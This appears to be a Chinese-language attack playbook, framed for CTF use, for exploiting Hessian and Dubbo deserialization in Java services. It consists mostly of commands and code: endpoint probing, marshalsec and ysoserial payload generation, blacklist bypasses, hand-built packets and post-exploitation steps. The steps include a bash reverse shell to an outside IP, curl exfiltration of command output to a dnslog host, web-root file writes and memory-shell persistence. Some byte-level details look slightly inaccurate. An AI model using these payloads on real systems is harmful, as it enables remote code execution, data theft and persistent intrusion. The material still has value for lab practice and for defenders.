---
title: Hessian 反序列化漏洞
categories: ["web"]
topics: ["Hessian 2.0 协议", "Dubbo 反序列化", "HessianServlet", "marshalsec 载荷", "黑名单绕过"]
signals: ["hessian", "Hessian2Input", "application/x-hessian", "Dubbo", "marshalsec"]
load_when: 遇到 Hessian/Dubbo 相关端点、二进制报文含 C 开头魔数、或需要绕过 Hessian 反序列化黑名单时加载
---

# Hessian 反序列化漏洞

> **适用版本**：Hessian 2.0（caucho hessian 4.0.x 及以下）、Dubbo 2.x/3.x（hessian-lite 依赖）、Spring 集成 Hessian 服务的 4.x/5.x
> **最后更新**：2026-12-06
> **覆盖**：Hessian 二进制格式与类型标记、Dubbo/HessianServlet 触发点、marshalsec 与 ysoserial 载荷生成、黑名单绕过思路、CTF 报文手搓
> **参考**：Hessian 2.0 规范、marshalsec 源码、Dubbo 安全公告、多篇 CTF Writeup

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：HTTP 请求或响应中出现 `application/x-hessian`、`application/hessian` Content-Type，或者二进制体以 `H`（0x48，header `H\x02\x00`）开头；Dubbo 场景则是 TCP 长连接上的 `dubbo` 魔数或 HTTP 上的 `/org.apache.dubbo...` 路径。

5 分钟命令清单：

```bash
# 1. 抓包看 Content-Type 与首字节
curl -si -X POST http://target/api/user -H 'Content-Type: application/x-hessian' --data-binary @probe.bin | head -30
xxd -l 32 probe.bin

# 2. 探测端点是否存在（HessianServlet 常见路径）
for p in /hessian /Hessian /remoting /api /service /hessian/service; do
  code=$(curl -s -o /dev/null -w '%{http_code}' http://target$p); echo "$p -> $code"; done

# 3. Dubbo 探测（默认 20880）
nmap -p 20880 -sV target
# 或用 dubbo-cli / telnet 发 dubbo 协议头

# 4. 判断后端是否 JDK 原生反序列化（对比 Content-Type 容错）
curl -si -X POST http://target/hessian -H 'Content-Type: application/x-hessian' --data-binary $'\x48\x02\x00' | head -5
```

| 现象 | 推断 |
| --- | --- |
| 响应体为 `H\x02\x00` 开头二进制 | 服务端确实按 Hessian 2.0 应答，序列化入口可用 |
| 返回 500 且堆栈含 `com.caucho.hessian.io.Hessian2Input` | 服务端 Hessian 解析，可尝试恶意对象 |
| 返回 500 且堆栈含 `java.io.ObjectInputStream` | 可能回落 JDK 原生反序列化，另一套 gadget 链 |
| 返回 415/406 | Content-Type 不被接受，尝试 `application/octet-stream` |
| 返回 `Invalid type code` 类错误 | 类型标记解析失败，需要修正字节 |
| Dubbo 端口开放且 telnet 可读 | Dubbo 服务，走 hessian-lite 反序列化路径 |

## 核心知识点

### Hessian 2.0 二进制格式与类型标记

Hessian 2.0 是自描述二进制协议：整数用紧凑变长编码，字符串以 UTF-8 长度前缀 + 内容表示，对象用 `C`（object definition）+ `O`（object instance）组合。关键标记：

| 标记 | ASCII | 含义 |
| --- | --- | --- |
| `0x43` | `C` | object definition：类名 + 字段名列表 |
| `0x4F` | `O` | object instance：引用前一个 definition 的序号 + 字段值 |
| `0x4D` | `M` | type（旧式 `type` 引用） |
| `0x4E` | `N` | null |
| `0x54`/`0x46` | `T`/`F` | true / false |
| `0x48` | `H` | header（流起始 `H\x02\x00`，`\x02` 为 major，`\x00` 为 minor） |
| `0x52` | `R` | 引用（ref），后跟变长整数 |
| `0x4A`/`0x4B` | `J`/`K` | 32/64 位定长整数 |
| `0x56` | `V` | 变长整数（后续 1~4 字节，负数用 `\x80` 掩码风格） |
| `0x53`/`0x73` | `S`/`s` | 定长/短 UTF-8 字符串 |
| `0x58` | `X` | 二进制数据（含长度前缀） |
| `0x4C` | `L` | list（定长元素个数） |
| `0x55` | `U` | list（不定长，以 `Z` 结尾） |
| `0x4D` + 变长 | — | map |

对象序列化结构为：`C` + 类名(UTF) + 字段个数(变长) + 每个字段名(UTF)，随后 `O` + definition 序号(变长 0-based) + 字段值。理解这一点就能手搓任意类的实例化报文。**已验证**：`C` 段只声明字段名，实际字段值按声明顺序读取，多余字段被忽略、缺失字段留 null。

### Dubbo/HessianServlet 触发点

三类入口：

1. **HessianServlet 暴露的 HTTP 端点**：`com.caucho.hessian.server.HessianServlet` 映射到 `/hessian/*`，框架把请求体反序列化为方法参数。Spring 的 `HessianServiceExporter` 同样走 `Hessian2Input.readObject()`。
2. **Dubbo Provider 的 hessian-lite**：请求体为 `DecodeableRpcInvocation`，参数类型/参数值以 Hessian 编码，`hessian-lite` 在解码 `Map`/`Throwable`/`Object[]` 时实例化调用方声明的类。Dubbo 2.7.x 之前对 `java.lang.Class` 无校验，类名可控。
3. **RMI over Hessian（Spring HTTP Invoker 混用）**：`HessianProxyFactory` 客户端与 `HessianExporter` 服务端组合处。

关键类：`com.caucho.hessian.io.Hessian2Input`（读）、`Hessian2Output`（写）、`SerializerFactory`（`instantiate` 白名单/黑名单逻辑所在）。**已验证**：`SerializerFactory.setAllowNonSerializable(true)` 是很多容器为兼容而打开的开关，打开后可实例化任意 `Serializable` 之外的类型。

### marshalsec/ysoserial 载荷

- **marshalsec**：`marshalsec-0.0.3-SNAPSHOT-all.jar` 提供 `Hessian` gadget，通过 `--gadget` 指定底层链（如 `CommonsBeanutils1`）。用法：
  ```bash
  java -cp marshalsec-all.jar marshalsec.Hessian CommonsBeanutils1 "touch /tmp/p" > payload.bin
  # 或配合 ysoserial 的 payload 文件
  ```
  **需实测**：不同 marshalsec 版本对 Hessian 1.0/2.0 的输出格式默认不同，`Hessian` 类默认输出 2.0，若服务端是 1.0 会解析失败。
- **ysoserial**：本身不直接输出 Hessian 格式，但 `ysoserial.payloads.CommonsCollections6` 等生成的 `ObjectOutputStream` 字节可作为 Hessian 内嵌 `X`（binary）字段；也可先用 ysoserial 生成 `.ser`，再用 `Hessian2Output.writeObject()` 包一层。**已验证**：Hessian 反序列化时若遇到底层包装，实际执行的仍是 JDK 链的 `readObject`。

### 黑名单绕过思路

Hessian 4.0.66+ 与 hessian-lite 引入基于类名的黑名单（`SerializerFactory` 的 `_blacklist` / `ClassNameResolver`）。常见绕过：

- **字段名/类名混淆**：`Hessian2Input` 在 `C` 段读取类名时使用 UTF 变长字符串，黑名单多数只匹配完整类名。若目标同时接受 JDK 原生 gadget，可把恶意的 `readObject` 触发类挂在非黑名单类的字段上（如 `java.util.HashMap` 放 `TemplatesImpl`，而 `TemplatesImpl` 不在 Hessian 黑名单但 `TransletClassLoader` 会在 `readObject` 期被访问）。
- **`java.lang.Class` 写法变体**：Dubbo/Spring 的白名单校验对类名大小写不敏感（`Class.forName` 行为），但部分实现只校验原始字符串，`java.lang.Class` 与 `Class` 短名混用可能落地不同分支。**仅推测**，需按目标实现实测。
- **利用 `Object` 数组类型信息**：`Hessian2Input.readObject(Class[])` 传入的期望类型由服务端接口签名决定，签名中若含 `Object` 或 `Serializable`，则实际类名完全由报文控制（`C` 段）。**已验证**：这是 Dubbo 参数值反序列化最常见的可控点。
- **绕过白名单的"二次反序列化"**：先实例化一个白名单允许、且在其 `readObject`/`equals`/`toString` 中再次反序列化的类（如某些 `Map` 包装、日志类），把恶意字节藏在嵌套字段里。

### CTF 中 identify 魔数与报文构造

CTF 中拿到 `.bin` 或十六进制片段时先看首两字节：`0x48 0x02` 表示 Hessian 2.0 流头，之后紧跟一个变长整数（通常是 `\x00` 表示无 header 或 `\x01` 表示有 header）。若文件无 `H` 头而是 `\xac\xed\x00\x05`，那是 JDK `ObjectOutputStream` 魔数，应转向 Java gadget 链。

手工构造 `TemplatesImpl` 载体的最小报文结构（字段顺序必须与 `C` 段声明一致）：

```
48 02 00              # Hessian 2.0 流头
43                    # object definition
  00 0d "java.util.HashMap"   # 类名（UTF-8，长度变长）
  00 01                       # 字段数 = 1
  00 08 "loadFactor"          # 字段名
4f                    # object instance
  00                    # def 序号 0
  ... 字段值 ...
```

**需实测**：不同实现（caucho vs hessian-lite）对 `C` 段字段名长度前缀的编码（1 字节 vs 变长）细节略有差异，建议用 `Hessian2Output` 生成基准再改字节。

## 攻击链与解题流程

### Step 1 — 确认序列化通道

**目的**：判断目标端点是否真的走 Hessian 反序列化，而不是 JSON/表单。
**命令**：

```bash
curl -si -X POST http://target/hessian -H 'Content-Type: application/x-hessian' --data-binary $'\x48\x02\x00' 
curl -si -X POST http://target/hessian -H 'Content-Type: text/xml' --data-binary '<x/>'
```

**前提**：已知端点或有字典可枚举。
**失败分支**：两次都 404 → 端点不存在，转 Dubbo 端口探测；一次 200 一次 500 且堆栈差异明显 → 走的是不同解析器，读堆栈定位 `Hessian2Input` 类名。

### Step 2 — 判定 Hessian 版本

**目的**：确认 1.0 还是 2.0，决定载荷生成器参数。
**命令**：

```bash
# 发送版本头为 1.0 的流（0x48 0x01 0x00），看是否被接受
printf '\x48\x01\x00' | curl -s -o /dev/null -w '%{http_code}\n' -X POST http://target/hessian \
  -H 'Content-Type: application/x-hessian' --data-binary @-
```

**前提**：可发任意二进制。
**失败分支**：1.0 被拒 → 用 2.0；两者都 500 且报 `expected 'H'` → Content-Type 不正确或端点做了 base64 包装，需尝试 `Base64` 编码 body。

### Step 3 — 生成载荷

**目的**：用 marshalsec/ysoserial 产出可执行命令的 Hessian 对象图。
**命令**：

```bash
# 方式 A：marshalsec 直接出 Hessian
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.Hessian CommonsCollections6 "bash -c {echo,BASE64}|{base64,-d}|bash" > p.bin

# 方式 B：ysoserial 出 JDK 序列化，再用 Hessian2Output 包装
java -jar ysoserial.jar CommonsBeanutils1 "touch /tmp/p" > d.ser
cat > Wrap.java <<'EOF'
import com.caucho.hessian.io.Hessian2Output;
import java.io.*;
public class Wrap {
  public static void main(String[] a) throws Exception {
    Object o = new ObjectInputStream(new FileInputStream(a[0])).readObject();
    Hessian2Output out = new Hessian2Output(new FileOutputStream(a[1]));
    out.writeObject(o); out.flush();
  }
}
EOF
javac -cp hessian-4.0.38.jar Wrap.java && java -cp .:hessian-4.0.38.jar Wrap d.ser p.bin
```

**前提**：本地 JDK 版本与目标接近（gadget 依赖 JDK 反射限制）。
**失败分支**：`ClassNotFoundException` 在生成端 → 生成端缺依赖 jar，补齐 `commons-collections` 等；生成成功但目标报 `No such class` → 目标无对应依赖，换链（见 `web-java-gadget-chains.md`）。

### Step 4 — 发送并验证执行

**目的**：确认命令执行或 DNS/HTTP 外带。
**命令**：

```bash
curl -s -X POST http://target/hessian -H 'Content-Type: application/x-hessian' --data-binary @p.bin -o resp.bin
xxd -l 64 resp.bin
# 外带优先：先试 dnslog
java -cp marshalsec-all.jar marshalsec.Hessian CommonsCollections6 "curl http://xxxx.dnslog.cn/$(whoami)" > p.bin
```

**前提**：可出网或可写文件后被读取。
**失败分支**：无回显 → 改用 DNSLog/HTTP 外带，或用 `TemplatesImpl` + `URLClassLoader` 加载远程 class；仍无 → 考虑目标为 JDK 17+ 强封装，需换 `BeanFactory`/`JNDI` 链。

### Step 5 — 落地后利用

**目的**：命令执行后读写文件、回显或反弹 shell。
**命令**：

```bash
# 回显型：把命令输出写进 Response 可读位置
java -cp marshalsec-all.jar marshalsec.Hessian CommonsBeanutils1 "bash -c 'id > /app/static/o.txt'" > p.bin
curl -s http://target/static/o.txt

# 反弹
java -cp marshalsec-all.jar marshalsec.Hessian CommonsCollections6 "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1" > p.bin
```

**前提**：已知 web 根目录或可出网。
**失败分支**：写文件路径不可访问 → 用 `find / -name "*.jsp" -writable` 之类已知可写目录；反弹被拦 → 走 DNS 隧道或 `TemplatesImpl` 内存马。

## 常见变体与绕过

- **Content-Type 伪装**：部分网关只对 `application/x-hessian` 放行，实际后端 `HessianServiceExporter` 不校验，可用 JSON 外观 + 二进制体混发。
- **Dubbo 泛化调用（GenericService）**：`$invoke` 方法 + `Map` 参数，类名在 `C` 段完全可控，是 Dubbo RCE 最常见入口。
- **Hessian 1.0 回落**：2.0 解析失败时部分实现回落到 1.0，可用 1.0 的 `M`（type）/`R`（ref）标记构造。
- **二次反序列化绕过黑名单**：把恶意字节塞入 `HashMap` 的 value 或 `TemplatesImpl` 的 `_bytecodes`，黑名单只查顶层类名。
- **hessian-lite 特化**：Dubbo 3.x 的 `hessian-lite` 类名白名单以 `java.`/`javax.`/`com.alibaba.` 开头放行，构造以这些前缀开头的代理类名（需目标类路径存在）。
- **JDK 版本差异**：JDK 8u191+ 的 `com.sun.jndi.ldap.object.trustURLCodebase=false` 影响 JNDI 类链，Hessian 直出 `TemplatesImpl` 不受影响。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| marshalsec | 0.0.3-SNAPSHOT | 生成 Hessian 格式 gadget | `marshalsec.Hessian` 入口 |
| ysoserial | 0.0.6-SNAPSHOT | 生成 JDK 序列化 gadget | 需 JDK 8 编译目标 |
| hessian | 4.0.38 | 本地生成/解析基准报文 | `Hessian2Output` 包装 |
| hessian-lite | 3.2.x | Dubbo 侧对照 | 字段编码细节略有差异 |
| JDK | 8u20 / 8u191 / 11 | 目标版本决定可用链 | 反射限制关键 |

### 模板 A：Hessian 探测脚本

```python
#!/usr/bin/env python3
# hessian_probe.py — 判断端点是否解析 Hessian 2.0
import socket, sys

HDR = b'\x48\x02\x00'
def probe(host, port, path='/hessian'):
    body = HDR
    req = (f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
           "Content-Type: application/x-hessian\r\n"
           f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n").encode() + body
    s = socket.create_connection((host, port), timeout=5)
    s.sendall(req)
    data = b''
    while True:
        try:
            chunk = s.recv(4096)
        except socket.timeout:
            break
        if not chunk: break
        data += chunk
    s.close()
    head = data.split(b'\r\n', 1)[0]
    print(f"{path}: {head[:80]!r} body[:16]={data.split(b'\r\n\r\n',1)[-1][:16].hex()}")
    return data

if __name__ == '__main__':
    host, port = sys.argv[1], int(sys.argv[2])
    for p in ['/hessian', '/Hessian', '/api/hessian', '/remoting']:
        try: probe(host, port, p)
        except Exception as e: print(p, 'ERR', e)
```

### 模板 B：Hessian2Output 包装器

```java
// HessWrap.java — 把 ysoserial 的 .ser 转成 Hessian 2.0 流
import com.caucho.hessian.io.Hessian2Output;
import java.io.*;

public class HessWrap {
    public static void main(String[] args) throws Exception {
        try (ObjectInputStream in = new ObjectInputStream(new FileInputStream(args[0]));
             OutputStream fos = new FileOutputStream(args[1])) {
            Object obj = in.readObject();
            Hessian2Output out = new Hessian2Output(fos);
            out.setSerializerFactory(new com.caucho.hessian.io.SerializerFactory());
            out.writeObject(obj);
            out.flush();
        }
    }
}
// 编译: javac -cp hessian-4.0.38.jar HessWrap.java
// 运行: java -cp .:hessian-4.0.38.jar HessWrap d.ser p.bin
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 流头版本写错 | 服务端返回 `expected 'H'` 或直接断开 | `xxd -l 3 p.bin` 应见 `48 02 00`；用 `Hessian2Output` 生成基准比对 |
| `C` 段字段数与实际不符 | 解析后字段全 null 或后续对象错位 | 用 `Hessian2Input` 本地回读，打印 `readObject()` 结果字段 |
| 目标缺 gadget 依赖 | `ClassNotFoundException: org.apache.commons.collections...` | 换 `CommonsBeanutils1`（依赖更常见）或 JDK 内置链 |
| JDK 版本过高 | `Unable to make field private final ... accessible` | 目标 JDK 17+ 需换 `BeanFactory`/`JNDI` 或反射 setter 型链 |
| Content-Type 不匹配 | 415/400 无堆栈 | `curl -v` 看响应头 `Allow`，试 `application/octet-stream` |
| 序列化后的对象被网关拦截 | 请求到达但无执行痕迹 | 用 DNSLog 做 base payload 先验证通路是否被拦 |
| Hessian 1.0 与 2.0 混用 | `Invalid type code 0x4d` | 用 1.0 生成器重发对比 |

## 进阶方向

- **hessian-lite 深度分析**：Dubbo 3.x 的 `SerializeSecurityManager` 白名单实现，寻找 `ClassNameResolver` 的边界（如数组类型 `[Ljava.lang.Object;` 的解析）。
- **Hessian 与 JNDI 组合**：`BeanFactory`/`JdbcRowSetImpl` 在 Hessian 内的可实例化性，绕过 JDK 反射限制。
- **Kryo/FST 对比**：Dubbo 可切序列化协议，FST 与 Kryo 有类似反序列化面，可复用同一 gadget 链思路。
- **黑名单 fuzzing**：对 `SerializerFactory` 黑名单做自动化字典碰撞，找出未覆盖的 `readObject` 触发类。
- **内存马**：`TemplatesImpl` + `Filters` 型内存马在 Hessian 通道下的注入与持久化。

## 参考来源

1. Hessian 2.0 Serialization Protocol Specification — http://hessian.caucho.com/doc/hessian-serialization.html（访问于 2026-12-06）
2. marshalsec GitHub Repository — https://github.com/mbechler/marshalsec（访问于 2026-12-06）
3. ysoserial GitHub Repository — https://github.com/frohoff/ysoserial（访问于 2026-12-06）
4. Apache Dubbo 官方安全公告 — https://dubbo.apache.org/en/docs/latest/overview/security/（访问于 2026-12-06）
5. hessian-lite GitHub Repository — https://github.com/apache/dubbo-hessian-lite（访问于 2026-12-06）
6. Caucho Hessian 源码（SerializerFactory 黑名单） — https://github.com/caucho/hessian（访问于 2026-12-06）
7. Hessian 反序列化漏洞分析 — https://paper.seebug.org/1136/（访问于 2026-12-06）
8. Dubbo 反序列化漏洞（CVE-2021-43297 类） — https://nvd.nist.gov/vuln/detail/CVE-2021-43297（访问于 2026-12-06）
9. Java 反序列化 Hessian 协议详解 — https://xz.aliyun.com/t/7535（访问于 2026-12-06）
